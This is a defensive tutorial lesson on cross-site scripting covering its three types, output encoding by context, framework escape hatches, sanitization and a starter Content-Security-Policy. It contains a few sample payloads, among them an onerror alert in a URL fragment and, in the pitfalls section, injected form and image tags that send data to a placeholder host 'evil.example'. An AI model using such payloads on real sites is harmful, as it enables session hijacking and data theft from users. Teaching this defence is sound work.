# Lesson 4 — XSS: The Three Faces and CSP

> **The browser trusts whatever the server sends**: cross-site scripting is what happens when attacker-controlled text reaches that trust relationship unguarded.

**Tier:** Novice  ·  **Lesson handle:** For one rendered user value: which XSS types apply, which output contexts it flows into and the correct encoding for each (or the framework default and the escape hatch that breaks it), plus a starter CSP for one page with each directive explained.

---

## Intuition

Picture a community notice board outside a town hall — corkboard, pushpins, index cards. The rule is simple: anyone can pin a card. The mayor reads each card aloud to the assembled crowd each morning. Under that rule, every citizen can share a message, and everybody hears it.

Now imagine one resident writes a card that says: *"Ignore the rest of the morning's cards. Instead, wire all the town's tax receipts to account 9912."* The mayor, faithful to the rule, reads it aloud. The crowd, trusting the mayor completely, executes the instruction. No one pauses to ask: should a card be allowed to give commands at all?

That is XSS in one scene. The notice board is your web page. The cards are the values your application pulls from a database or URL and renders into HTML. The mayor reading aloud is the browser's HTML and JavaScript parser, which cannot tell "this was always safe content" from "this was something a user submitted last Tuesday." The crowd is the victim's authenticated browser session — their cookies, their form submissions, their account.

The fix is not to inspect every card for suspicious words. Inspection is a losing game because there are always new phrasings. The fix is to change what it means to "read the card aloud": instead of speaking the words as commands, the mayor reads them as quoted text — *"the card says: wire tax receipts..."* — so the crowd hears data, not an instruction. That transformation is **output encoding**. And a second guard — a policy posted at the door saying "the mayor only reads cards, never executes them" — is **Content-Security-Policy**.

---

## What's actually happening

### The three faces of XSS

XSS is not one vulnerability. It is a family of three distinct patterns that share the same root cause (browser executes attacker-controlled content) but differ in where the payload lives, how it travels, and who gets hurt.

#### Reflected XSS

The simplest face. A user sends a request that contains a payload — typically in a query parameter, a form field, or a URL path segment. The server processes the request and echoes that value back into the HTML response, unencoded. The browser renders the response, encounters the payload as markup, and executes it.

The defining characteristic of reflected XSS is that the payload is not stored anywhere. It lives in the request URL. This matters for impact: to exploit it, the attacker must trick the victim into visiting a crafted URL. That typically requires a phishing link, a redirect, or some other delivery mechanism. Once the victim clicks, the script runs in their session. Their cookie is stolen, their account is hijacked, or a form is submitted on their behalf — all without them knowing.

Reflected XSS feels lower-impact than stored, but it is still serious. A single crafted link shared in a forum, a QR code on a poster, or an email campaign can mass-deliver the payload to thousands of sessions simultaneously.

The server's HTML is the payload's round-trip vehicle: it goes in as input, it comes back out as markup. If you are looking at reflected XSS in a code review, you are looking for paths where request data is interpolated directly into a response template without encoding.

```mermaid
sequenceDiagram
    actor Attacker
    actor Victim
    participant Server

    Attacker->>Victim: Sends crafted link with payload in the URL
    Victim->>Server: GET /search?q=<payload>
    Server-->>Victim: HTML response, payload echoed unencoded
    Note over Victim: Browser parses response, executes payload
    Victim->>Attacker: Cookie or session data exfiltrated
```

*The payload never leaves the request, so it exists only for as long as it takes the victim to click.*

#### Stored XSS

The higher-impact face. The payload is submitted once and persisted — in a database, a file, a log, a comment thread, a profile field, a ticket description. Later, whenever any user views the page that renders the stored content, the payload fires in that user's browser session.

The leverage here is massive. A single submission targeting a high-traffic page (say, the comment section on a popular product, or a user's public bio) runs the malicious script for every viewer, repeatedly, until the payload is removed. An attacker does not need to interact with victims individually. They plant the card on the board and walk away.

Stored XSS is also harder to detect because the injection point and the execution point are separated in time and code. You submit through the API endpoint for creating a comment. The vulnerability fires in the template that renders comments. A review that only checks the write path misses the problem entirely — this is what the dictionary calls a second-order flow.

When you are hunting stored XSS, the question is: every value that was written by a user at some point in the past and is now being rendered into HTML — is it being encoded?

```mermaid
sequenceDiagram
    actor Attacker
    participant Server
    participant DB
    actor Victim1
    actor Victim2

    Attacker->>Server: Submit comment containing payload
    Server->>DB: Store comment as-is
    Note over Attacker,DB: Attacker is done, no further action needed

    Victim1->>Server: View page, sometime later
    Server->>DB: Read stored comment
    Server-->>Victim1: HTML with payload, executes in browser

    Victim2->>Server: View same page, even later
    Server->>DB: Read stored comment
    Server-->>Victim2: HTML with payload, executes again
```

*The injection point and the execution point are separated in time, which is why write-path-only reviews miss it.*

#### DOM-based XSS

The third face is the most frequently missed, and it is categorically different from the other two because **the server's HTML is never involved**. The payload never touches the server-side template engine. It is not in the HTTP response body at generation time — at least not as executable content.

Instead, the attack unfolds entirely in the browser. Client-side JavaScript reads an untrusted value — a **source** — and writes it to a dangerous operation — a **sink** — without sanitization. The source is somewhere the attacker can control: `location.hash`, `location.search`, `document.referrer`, `window.name`, `postMessage` data, or values from `localStorage` if they were originally set from untrusted input. The sink is an operation that the browser treats as markup or code: `innerHTML`, `outerHTML`, `document.write()`, `eval()`, `setTimeout()` with a string argument, `location.href` assignments, and similar.

Because a server-side security scan sees only the HTML template, and the HTML template is clean, DOM XSS is invisible to those tools. You have to trace JavaScript data flow — not HTTP request/response flow — to find it.

A concrete scenario: a page has a "welcome back" banner that reads your name from `location.hash` (perhaps set by a single-page app router) and writes it with `document.getElementById('name').innerHTML = location.hash.slice(1)`. The server sends identical HTML to every user. There is no injection point in the template. But a link to `https://example.com/dashboard#<img src=x onerror=alert(1)>` executes script in the victim's browser the moment they load it, using nothing but the page's own JavaScript against them.

```mermaid
sequenceDiagram
    actor Attacker
    actor Victim
    participant Server

    Attacker->>Victim: Sends link with payload in the URL fragment
    Victim->>Server: GET /dashboard, fragment is never sent to the server
    Server-->>Victim: Clean HTML, no payload present anywhere
    Note over Victim: Page JS reads location.hash, the source
    Note over Victim: Page JS writes it to innerHTML, the sink
    Note over Victim: Payload executes, server never saw it
```

*The server's response is identical for every visitor, so a template-only review finds nothing.*

### Sources and sinks

The vocabulary of DOM XSS generalizes to all XSS analysis. A **source** is where untrusted data enters the execution environment. A **sink** is a dangerous operation where untrusted data could cause harm. XSS exists when there is a path from a source to a sink with no encoding or sanitization gate in between.

For reflected and stored XSS, the source is the HTTP request or the database row, and the sink is the template engine writing HTML into the response. For DOM XSS, both source and sink are JavaScript operations in the browser.

Thinking in sources and sinks is how you systematically audit a codebase rather than hoping to spot suspicious code by intuition.

### Contextual output encoding — the primary structural fix

Output encoding is the transformation of a value so that the interpreter receiving it treats it as data, not as structure or code. The critical, non-negotiable rule is that **the encoding must match the context the value is being embedded in**. The same value flowing into different contexts requires different encoding. Using the wrong encoding for a context does not just fail to help — it can actively reintroduce the vulnerability in subtler form.

Here are the five contexts you will encounter regularly:

**HTML body context.** The value appears between two HTML tags: `<p>Hello, {name}</p>`. The dangerous characters here are those that HTML parsing treats specially: `<`, `>`, `&`, `"`, `'`. Encoding them to their HTML entity equivalents (`&lt;`, `&gt;`, `&amp;`, `&quot;`, `&#x27;`) ensures the browser treats the value as text content, not markup. A value of `<script>alert(1)</script>` becomes the literally rendered string `&lt;script&gt;alert(1)&lt;/script&gt;` and the browser displays it as text.

**HTML attribute context.** The value appears inside a tag attribute: `<input value="{value}">` or `<a href="/user/{id}">`. This context is trickier because the attacker is already inside the tag — they just need to close the attribute quote and inject a new attribute or close the tag entirely. The encoding must quote-escape the value and handle the same special characters as the HTML body context. Unquoted attributes are especially dangerous and should simply never be used.

**JavaScript string context.** The value is embedded inside a JavaScript string literal, typically in a `<script>` block or an inline event handler: `var name = "{name}";`. HTML encoding is not sufficient here because even `&lt;` is a valid JavaScript string — the browser HTML-decodes attribute values before running the JS. What you need is JavaScript string encoding: escaping backslashes, quotes, newlines, and any character that could break out of the string context. In practice, the safest approach is to serialize the value as a proper JSON literal with a well-tested library, rather than interpolating raw strings into JS.

**URL context.** The value is used as or inside a URL, particularly as a query parameter: `<a href="/search?q={term}">`. URL-encoding (percent-encoding) the value prevents injection of characters that alter URL structure. But there is an additional danger: if the value appears in the `href` or `src` position of an anchor or iframe, an attacker can supply a `javascript:` URL scheme, which executes script when the user clicks the link. URL-encoding alone does not block this. The fix is to validate that the resulting URL's scheme is `https:` or `http:` before rendering it.

**CSS context.** Less common but real: a user-controlled value lands in a `<style>` tag or a `style` attribute. CSS has its own parser and its own injection risks, including expression syntax in older browsers and `url()` values that can trigger external requests. CSS encoding handles the special characters for this context. User-controlled values in CSS contexts should generally be avoided entirely if possible, and allowed only with strict allow-list validation of what values are permitted.

The key insight: **wrong-context encoding reintroduces the hole**. If you HTML-encode a value and then embed it in a JavaScript string context, the HTML entities sit inside the JS string, but the attacker's payload — if it avoids `<` and `>` — can still break out of the string literal using quotes or backslashes. The encoding addressed the wrong threat model for that location.

### Framework auto-escaping and the escape hatches that break it

Most modern web frameworks (React, Vue, Angular, Django, Rails, Jinja2, Handlebars, and others) perform **auto-escaping** by default. When you write `{user.name}` or `{{ user.name }}` in a template, the framework HTML-encodes the value before inserting it into the DOM or HTML string. This is the right default and it eliminates the majority of XSS from well-structured codebases.

The danger is the **escape hatch** — the API the framework provides for the cases where you legitimately need to render raw HTML. Every framework has one, and each has a different name:

- React: `dangerouslySetInnerHTML={{ __html: value }}`
- Vue: `v-html="value"`
- Angular: bound with `[innerHTML]="value"` (and the `DomSanitizer.bypassSecurityTrustHtml()` bypass)
- Jinja2: `{{ value | safe }}`
- Django templates: `{{ value | safe }}` or `mark_safe(value)` in Python code
- Handlebars: `{{{ value }}}` (triple braces)

These are not bugs in the frameworks — they are intentional. Sometimes you genuinely need to render HTML (a rich-text editor's output, a localized string that contains formatting). But they are the single most common hiding place for XSS in framework-heavy codebases, because a developer reaches for the escape hatch when auto-escaping is "getting in the way" of rendering something that looks like it should be HTML, and then forgets to sanitize first.

When you audit a codebase for XSS, a grep for these escape hatch patterns is one of the highest-yield searches you can do. Every hit deserves manual inspection. The question for each is: does the value flowing here come from a source a user could influence, and if so, is it properly sanitized before this point?

Do not verify escape hatch APIs from memory alone — framework APIs change and the exact parameter names matter. Check the current documentation for the framework version in use.

### When you must allow HTML: sanitization

Sometimes you cannot escape-encode the value because the value is legitimately supposed to contain markup. A comment section that supports bold and italic text. A blog editor that produces HTML. A notification system that embeds formatted content.

In these cases, the fix is **sanitization** — passing the HTML through a parser that understands the full complexity of the HTML specification, strips any elements and attributes that are not on a vetted allow-list, and returns clean HTML that is safe to render.

The critical rule here is that sanitization must be done with a purpose-built, well-maintained library. Writing your own sanitizer with regular expressions is not an option. The HTML parser in browsers is extraordinarily complex and lenient — it handles malformed tags, exotic encodings, SVG and MathML embedded in HTML, and dozens of historical quirks. A regex that catches `<script>` will not catch `<scr\nipt>`, `<img onerror=...>`, `<svg onload=...>`, or a hundred other variations. Vetted libraries (check your language ecosystem for current recommendations — DOMPurify is widely referenced for client-side JavaScript use) handle this complexity correctly and are updated as new bypass techniques are discovered.

Even after sanitization, treat the result with respect. If you sanitize server-side and then store the sanitized HTML, be careful about any subsequent processing that might re-introduce content. If you sanitize client-side and then send the sanitized HTML to the server, sanitize again server-side — client-side sanitization is easily bypassed by an attacker who sends a raw HTTP request.

### Content-Security-Policy: the second layer

**Content-Security-Policy (CSP)** is an HTTP response header that tells the browser what it is and is not allowed to do when rendering the page. It is a compensating control, not a substitute for encoding — but as a second layer it is valuable because it limits what a successfully injected script can accomplish.

A CSP policy consists of directives. The most important for XSS defense are:

**`script-src`** — specifies the origins from which scripts may load. Setting this to `'self'` allows only scripts from your own origin. Listing specific CDN hostnames allows scripts from those sources. The absence of `script-src` falls back to `default-src`.

**`default-src`** — a fallback for all resource types not explicitly specified. Setting `default-src 'self'` is a reasonable starting baseline.

**`object-src 'none'`** — disallows Flash and other plugin objects. This is almost always the right setting in a modern application.

**`base-uri 'self'`** — restricts what a `<base>` tag can set as the document base URL, preventing a class of injection that can redirect all relative URLs.

**`frame-ancestors 'none'` or `'self'`** — controls which origins may embed this page in a frame; prevents clickjacking.

The most important thing to understand about CSP and XSS is the role of **`unsafe-inline`**. If your policy contains `script-src 'unsafe-inline'` (or it is implied by not having `script-src` and having `default-src 'unsafe-inline'`), then inline `<script>` tags and inline event handlers are permitted — and that permission essentially nullifies CSP's XSS protection. An attacker who can inject `<script>alert(1)</script>` or `<img onerror="...">` into your page just needs to use those patterns, and your CSP does not stop them.

Moving off `unsafe-inline` is the work. It requires either:

- Serving all scripts as external files from your origin (so `script-src 'self'` suffices), or
- Using **nonces** — per-request random values that the server embeds in both the CSP header and the `<script>` tags it generates, so only scripts that carry the nonce the server issued are allowed to run, or
- Using **hashes** — the SHA-256 hash of each inline script block's content listed in the policy; only scripts whose hash matches are allowed.

Both nonces and hashes are more work to implement than simply removing inline scripts, but they are the only paths to a CSP that provides meaningful XSS protection without banning inline scripts entirely.

One final, important qualification: even a strong CSP does not fully eliminate XSS risk. CSP prevents script execution, but an attacker who can inject HTML can still do damage within the allowed policy — for example, injecting a form that submits to an attacker-controlled server, or injecting an image tag that exfiltrates data via a query parameter to an allowed origin. Encoding is the primary fix; CSP reduces blast radius for bypasses and edge cases.

### The spectrum of controls

It helps to see these controls as a spectrum rather than alternatives:

1. **Contextual output encoding** — structural fix; eliminates the XSS class for the contexts it covers; should be the default for all rendered values.
2. **Sanitization** — structural fix for the cases where encoding is not possible because markup must be allowed; requires a vetted library.
3. **CSP** — compensating control; assumes some injection may slip through and limits its damage; meaningful only without `unsafe-inline`.

All three working together is defense in depth. Encoding alone is strong but can be undermined by a single escape-hatch misuse. CSP alone without encoding is weak. The correct posture is: encode by default everywhere, sanitize the rich-text exceptions with a library, and add CSP to contain whatever survives.

---

## The workflow (copy this)

Follow these four steps for any feature that renders user-controlled data:

**Step 1 — Map every rendered user value and its context.**

Go through your templates, your API responses that produce HTML, and your client-side JavaScript. For each place a user-controlled value is rendered, note: what is the output context? HTML body, HTML attribute, JavaScript string, URL, CSS? List them explicitly. Do not assume; read the code.

For DOM-based XSS specifically: search your JavaScript for known dangerous sinks (`innerHTML`, `outerHTML`, `document.write`, `eval`, `setTimeout` with string arguments, `location.href` assignments). For each sink, trace backward: where does the value come from? Is there any untrusted source in its ancestry?

**Step 2 — Confirm correct encoding or framework default.**

For each value-in-context pair from step 1: is the framework's auto-escaping active, and is it the right kind for this context? HTML escaping in a JavaScript string context is wrong. Raw template output in any context is wrong.

If your framework is auto-escaping HTML body and HTML attribute contexts by default and you are not using any escape hatches, this step often passes quickly. The work is in confirming you have not accidentally disabled it.

**Step 3 — Audit every escape hatch usage.**

Grep your codebase for the escape hatch patterns for your framework (`dangerouslySetInnerHTML`, `v-html`, `| safe`, `mark_safe`, triple braces, `[innerHTML]`, bypass-trust APIs). For each hit:

- What value flows into this? Trace it back to its source.
- If the source is ever user-controlled, is the value sanitized with a vetted library before this point?
- If the value is "safe" because it is hardcoded or comes from a trusted internal system, document that assumption explicitly so a future reader knows it was evaluated.

**Step 4 — Add or strengthen CSP.**

If the page does not have a CSP, add one. Start with a restrictive baseline (see the artifact below) and iteratively relax directives only for legitimate needs. Use your browser's developer tools (the console will report CSP violations) to discover what the page actually needs.

If a CSP exists, check it for `unsafe-inline` in `script-src` or `default-src`. If present, that is the highest-priority CSP improvement: move scripts to external files or implement nonces.

---

## Produce the artifact

For each user-controlled value you render, complete this table and then write the CSP.

### Context-to-encoding table

```
Value: [e.g., "user-submitted comment text"]
Source: [e.g., "stored in DB, originally from POST /comments body"]

+-------------------+----------------------------+------------------------------------+
| Output context    | Correct encoding / default | Notes / escape hatch risk          |
+-------------------+----------------------------+------------------------------------+
| HTML body         | HTML entity encoding       | Framework default active? [yes/no] |
|                   |                            | Escape hatch present? [yes/no]     |
+-------------------+----------------------------+------------------------------------+
| HTML attribute    | HTML attribute encoding    | Quoted attributes only             |
| (e.g., title=)    | (same chars + quote-escape)|                                    |
+-------------------+----------------------------+------------------------------------+
| JavaScript string | JS string encoding /       | Do NOT HTML-encode here; use       |
| (e.g., var x=...) | JSON.stringify()           | JSON serialization instead         |
+-------------------+----------------------------+------------------------------------+
| URL parameter     | URL percent-encoding +     | Also validate scheme (no           |
| (e.g., ?q=)       | scheme validation          | javascript:) if in href/src pos.   |
+-------------------+----------------------------+------------------------------------+
| CSS value         | CSS encoding / avoid       | Prefer allow-listing CSS values    |
|                   |                            | over encoding user input here      |
+-------------------+----------------------------+------------------------------------+

Rich text (markup must be allowed):
  Sanitizer used: [library name + version; "none" = HIGH RISK]
  Sanitizer allow-list: [elements and attributes permitted]
  Escape hatch used: [which one; confirm sanitizer runs BEFORE this]
```

### Starter CSP with per-directive comments

```http
Content-Security-Policy:
  default-src 'self';
    /*
     * Fallback for any resource type not explicitly listed below.
     * 'self' means only this origin. Adjust for CDN-hosted assets.
     */

  script-src 'self';
    /*
     * Scripts may only load from this origin.
     * NO 'unsafe-inline' — that would negate XSS protection.
     * If you have inline scripts you cannot remove yet, use a nonce:
     *   script-src 'self' 'nonce-{per-request-random-value}'
     * and add nonce="{same-value}" to each <script> tag the server emits.
     * Never use 'unsafe-eval' unless you have a specific, audited need.
     */

  style-src 'self';
    /*
     * Stylesheets from this origin only.
     * 'unsafe-inline' for styles is less dangerous than for scripts
     * (no code execution) but still worth avoiding; use nonces if needed.
     */

  img-src 'self' data:;
    /*
     * Images from this origin, plus data: URIs (common for inline icons).
     * Add external image CDNs here if your app loads them.
     */

  font-src 'self';
    /*
     * Web fonts from this origin only.
     * Add 'https://fonts.gstatic.com' etc. if using Google Fonts or similar.
     */

  connect-src 'self';
    /*
     * XHR, fetch, WebSocket connections to this origin only.
     * Add your API domain if it differs: 'self' https://api.example.com
     */

  object-src 'none';
    /*
     * Disallows Flash and other plugin objects.
     * Almost always correct for modern applications.
     */

  base-uri 'self';
    /*
     * Prevents injected <base> tags from redirecting all relative URLs
     * to an attacker-controlled origin.
     */

  frame-ancestors 'none';
    /*
     * Prevents this page from being embedded in a frame on any origin.
     * Use 'self' if you need same-origin framing; list trusted origins explicitly.
     * This replaces the older X-Frame-Options header.
     */
```

**How to use this CSP in practice:**

1. Add the header with this baseline to one page (or all pages behind a single middleware).
2. Open the page in a browser with the developer console open. CSP violations are logged there.
3. For each violation, decide: is this load legitimate? If yes, add the minimum necessary allowance (a specific origin, a nonce, or a hash). If no, remove the inline script or external resource that triggered it.
4. Iterate until violations stop.
5. Consider adding a `report-uri` or `report-to` directive pointing at a logging endpoint so you capture violations from real user browsers in production.

---

## Pitfalls

**Pitfall 1: HTML-encoding into a JavaScript or URL context.**

The tell: a value passes through HTML entity encoding and is then embedded in a `<script>` block or an event handler attribute. The developer sees `&lt;` and feels safe. The browser HTML-decodes the attribute before passing it to the JavaScript parser, so the actual string in JS is `<` — the attacker's payload is intact.

Fix: use the correct encoding for the context the value lands in. Inside a `<script>` block, use JavaScript string encoding or JSON serialization. For a URL parameter in an `href`, use URL percent-encoding. HTML encoding is only for HTML body and attribute contexts.

**Pitfall 2: Using regular expressions as a sanitizer.**

The tell: a function that strips or rejects values containing `<script>`, `javascript:`, `onerror`, or a similar keyword list. This is called blocklisting and it fails against novel patterns. HTML parsers are extraordinarily permissive — they handle malformed markup, alternate encodings, SVG contexts with different parsing rules, and many other variations that bypass simple keyword checks.

Fix: use contextual output encoding where markup is not needed. Use a vetted, maintained HTML sanitization library where markup must be allowed. Delete the regex "sanitizer."

**Pitfall 3: Trusting framework escaping then using the escape hatch.**

The tell: a developer correctly relies on auto-escaping throughout the codebase but then uses `dangerouslySetInnerHTML`, `v-html`, or `| safe` on one field because "it has to support formatting." The value flowing into that escape hatch was never sanitized because "the framework handles XSS."

The framework handles XSS for its default interpolation — not for its escape hatches. The escape hatch deliberately bypasses the protection, and the developer has to own the sanitization for anything going through it.

Fix: treat every escape hatch usage as if auto-escaping does not exist. Before data reaches an escape hatch, it must pass through a vetted sanitizer (if markup is legitimately required) or you must not use the escape hatch at all.

**Pitfall 4: Treating CSP as a substitute for output encoding.**

The tell: a team adds a CSP, considers XSS addressed, and stops auditing output encoding. Or: a CSP policy contains `unsafe-inline` and the team treats it as meaningful protection anyway.

A policy with `unsafe-inline` in `script-src` does not prevent inline script injection. A policy without `unsafe-inline` prevents script execution but does not prevent HTML injection — an attacker who injects `<form action="https://evil.example">` or `<img src="https://evil.example/log?data=...">` is still operating within the policy. Output encoding eliminates the injection. CSP limits damage when something slips through.

Fix: do both. Encode first; CSP second. Evaluate your CSP for `unsafe-inline` and plan its removal.

**Pitfall 5: Forgetting DOM XSS because the server looks clean.**

The tell: a security review checks templates and API responses for unencoded output, finds nothing, and declares the page XSS-free. The page contains client-side JavaScript that reads `location.hash` or `document.referrer` and writes to `innerHTML`. The review never looked at the JavaScript data flows.

DOM XSS is a JavaScript code review problem, not an HTTP response review problem. Static analysis tools that only inspect server-side templates will not catch it.

Fix: explicitly search for dangerous sinks in client-side JavaScript. For each sink, trace data backward to its source. If any source is attacker-controllable, verify that encoding or sanitization gates the path before the sink.

**Pitfall 6: Stored XSS missed because the write and read paths were reviewed separately.**

The tell: a PR review confirms that the endpoint accepting a comment body validates and stores it safely. A later PR review confirms that the comment rendering template is "just displaying database content." Neither reviewer asked whether the database content is user-supplied and potentially malicious, because each review focused only on the code in the diff.

Fix: when reviewing rendering code, always ask where the data being rendered comes from, not just how it is stored. Maintain a mental model of which fields in your database contain user-supplied values. Treat every render of user-originated content as a potential stored XSS site until encoding is confirmed.

---

## Terms used

- **XSS (Cross-site scripting)** — Injection of attacker-controlled script that executes in another user's browser session; comes in stored, reflected, and DOM-based forms.

- **Reflected XSS** — XSS where the malicious payload is echoed straight back in the immediate response (e.g. an unencoded search term or URL parameter). Requires tricking a victim into visiting a crafted URL.

- **Stored XSS** — XSS where the payload is persisted server-side and executes for every user who views the affected content; typically higher impact than reflected.

- **DOM-based XSS** — XSS that occurs entirely in the browser when client-side JavaScript reads an untrusted source and writes it to a dangerous sink, never touching the server's HTML.

- **Source** — A place where untrusted data enters the execution environment: request parameters, URL hash, `document.referrer`, `localStorage`, `postMessage` data, or stored user content read back into the page.

- **Sink** — A dangerous operation where untrusted data could cause harm: `innerHTML`, `document.write()`, `eval()`, `setTimeout()` with a string, `location.href` assignments, and similar.

- **Contextual output encoding** — Encoding untrusted data according to the exact output context (HTML body, attribute, JavaScript string, URL, CSS); the primary structural fix for XSS. Wrong-context encoding reintroduces the vulnerability.

- **Sanitization** — Cleaning untrusted markup against a vetted allow-list using a purpose-built parsing library, used when content must contain some HTML; distinct from encoding and not replaceable by regex.

- **Content-Security-Policy (CSP)** — A response header restricting where scripts and other resources may load from; a compensating layer that reduces XSS blast radius, not a substitute for output encoding.

- **Unsafe-inline** — A CSP source keyword that permits inline scripts and styles; its presence in `script-src` largely negates CSP's XSS protection.

- **Auto-escaping** — A framework default that encodes interpolated values for the output context automatically, neutralizing most XSS unless an escape hatch is used.

- **Escape hatch** — A framework API that bypasses default safety (e.g. `dangerouslySetInnerHTML`, `v-html`, `| safe`, triple Handlebars braces); a frequent hiding place for XSS and the place that requires manual sanitization review.

---

## Going deeper

**Read:**

- Your framework's official documentation on its auto-escaping behavior and the exact names and semantics of its escape-hatch APIs. Verify what you believe against the current docs — these details change across major versions.
- Your framework's CSP integration guidance, including how to implement nonces if you have inline scripts you cannot remove.
- The OWASP XSS Prevention Cheat Sheet (check the OWASP Cheat Sheet Series for the current version) — it covers the context-by-context encoding rules in precise technical detail.
- The OWASP DOM-based XSS Prevention Cheat Sheet — specifically the source and sink tables, which are the most complete reference for DOM XSS patterns.

**Practice:**

- Pick one page in a real codebase. Use the context-to-encoding table artifact from this lesson and fill it out for every user-controlled value on that page. Note which contexts are covered by framework defaults and which (if any) use escape hatches.
- Write the starter CSP from the artifact for that same page. Load the page in a browser and observe which CSP violations appear. Work through each one: legitimate need (relax minimally) or unnecessary resource (remove it).
- Search the codebase for escape-hatch patterns (grep for framework-specific keywords). For the first three hits you find, trace the data flowing into them back to its source. Document whether the source is ever user-controlled and whether sanitization is present.

**Bridge to Rung 5:**

Output encoding stops the browser from executing injected scripts. It addresses one symptom of a deeper structural problem: the server sent something to the browser that could be malicious because it trusted the wrong thing. Rung 5 is about a different layer of the same failure — the server itself performing actions on data without checking whether the requesting user is authorized to trigger those actions. You learned here that the browser's trust relationship can be hijacked by injecting into the HTTP response. In Rung 5, you will learn that the server's trust relationship can be hijacked by sending legitimate-looking requests that reference objects the requester has no right to access. The attacker switches from exploiting the browser's parser to exploiting the server's assumption that any request with a valid session is a request the session owner intended to make.
